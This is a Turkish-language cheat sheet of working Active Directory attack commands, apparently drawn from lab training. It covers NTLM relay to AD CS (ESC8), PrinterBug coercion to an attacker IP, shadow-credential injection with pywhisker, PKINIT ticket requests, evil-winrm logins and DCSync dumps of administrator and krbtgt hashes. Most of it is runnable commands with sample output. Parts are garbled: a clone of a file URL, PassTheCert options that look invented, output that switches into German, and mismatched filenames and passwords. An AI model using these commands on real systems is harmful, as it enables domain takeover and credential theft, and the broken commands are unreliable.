## Genel Bilgi

**PKINIT** (Public Key Cryptography for Initial Authentication) — X.509 Sertifikaları

**AD CS NTLM Relay Saldırısı (ESC8):** NTLM Relay kullanarak Active Directory Certificate Services (AD CS) üzerinden başka bir hesap adına kimlik doğrulama sertifikası elde etme tekniğidir.

## Impacket

```bash
# -t: Relay yapılacak sunucu | --adcs: AD CS | -smb2support: SMBv2 desteği | --template: Kerberos için kullanılabilecek sertifika şablonu
impacket-ntlmrelayx -t http://CertificateServer-IP/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication
```

## Certipy

- **Certificate Server IP** = CA
- **Domain Controller** = DC

```bash
pip install certipy-ad

# Ön Koşul Kontrolü (Prerequisites Check)
certipy-ad find -u 'username@domain' -p 'Pass123!' -dc-ip DC_IP -target CA.IP
certipy-ad find -u 'user' -p 'pass' -dc-ip DC_IP -username target_admin

# 1. PrinterBug (HTTP veya HTTPS = True)
# Depo: https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py (Krbrelayx)
git clone https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py
python3 printerbug.py INLANEFREIGHT.LOCAL/<USER>:"<PLAINTEXT_PASSWORD>"@<TARGET_IP> <ATTACKER_IP>

impacket-secretsdump \
  -k -no-pass \
  -dc-ip 10.129.234.109 \
  -just-dc-user Administrator \
  'INLANEFREIGHT.LOCAL/DC01$'@DC01.INLANEFREIGHT.LOCAL

# 2. Pywhisker
git clone https://github.com/ShutdownRepo/pywhisker
pip install -r requirements.txt

python3 pywhisker.py --dc-ip 10.129.234.109 -d INLANEFREIGHT.LOCAL -u wwhite -p 'package5shores_topher1' --target jpinkman --action add
```

Örnek çıktı:

```text
[*] Searching for the target account
[*] Target user found: CN=Jesse Pinkman,CN=Users,DC=inlanefreight,DC=local
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID: 3496da7f-ab0d-13e0-1273-5abca66f901d
[*] Updating the msDS-KeyCredentialLink attribute of jpinkman
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[*] Converting PEM -> PFX with cryptography: eFUVVTPf.pfx  # PFX Dosyası
[+] PFX exportiert nach: eFUVVTPf.pfx
[i] Passwort für PFX: bmRH4LK7UwPrAOfvIx6W  # Parola
[+] Saved PFX (#PKCS12) certificate & key at path: eFUVVTPf.pfx
[*] Must be used with password: bmRH4LK7UwPrAOfvIx6W
[*] A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools
```

```bash
# 3. Certipy-AD ile TGT alma
certipy-ad auth -pfx WA0y5Wvh.pfx -username jpinkman -domain inlanefreight.local  -dc-ip 10.129.4.236 -password YwOt9ukrIsfNYFRTk31Y
export KRB5CCNAME=/tmp/jpinkman.ccache
klist

# 3 (Alternatif). gettgtpkinit.py ile TGT alma
git clone https://github.com/dirkjanm/PKINITtools.git && cd PKINITtools
pip3 install -r requirements.txt
pip3 install -I git+https://github.com/wbond/oscrypto.git

python3 gettgtpkinit.py -cert-pfx /home/sako/user.pfx -pfx-pass bmRH4LK7UwPrAOfvIx6W -dc-ip 10.129.234.109 INLANEFREIGHT.LOCAL/jpinkman /tmp/jpinkman.ccache
export KRB5CCNAME=/tmp/jpinkman.ccache
klist

evil-winrm -i dc01.inlanefreight.local -r inlanefreight.local

# 4. Relay → Sertifika (Cert)
impacket-ntlmrelayx -t ldaps://DC.domain.local --adcs-device-interface \
  http://$ATTACKER_IP:9061 --template VulnerableCert -smb2support --quiet &

# 5. Kimlik Doğrulama (Auth) ve DCSync
secretsdump.py -k -no-pass inlanefreight.local/<USER>@10.129.234.174
```

## PassTheCert

```bash

git clone https://github.com/AlmondOffSec/PassTheCert/

python3 PassTheCert.py relay -br -t ldaps://10.10.10.10 \
  --template VulnerableCert --template-name MachineAuth \
  --ca-name "Domain CA" --dns-hosts-file ./hosts.txt \
  -lf ./certs/ --no-validate-certs --quiet && \
  
sleep 3 && \
  
for cert in ./certs/*.pfx; do
  echo "[+] Abusing: $cert" && \
  certipy auth -pfx "$cert" -username "$(basename "$cert" .pfx | sed 's/\..*//')$" \
    -domain domain.local -dc-ip 10.10.10.10 \
    -dcsync domain.local/administrator,domain.local/krbtgt
done

python3 printerbug.py domain.local/relay@target.host "http://10.10.14.5:80" & \
python3 PassTheCert.py relay -br -t ldaps://10.10.10.10 --template VulnerableCert \
  --dns-hosts-file hosts.txt -lf ./certs/ --quiet & sleep 5 && \
certipy auth -pfx ./certs/*.pfx -username '*$' -domain domain.local \
  -dc-ip 10.10.10.10 -dcsync domain.local/administrator
```

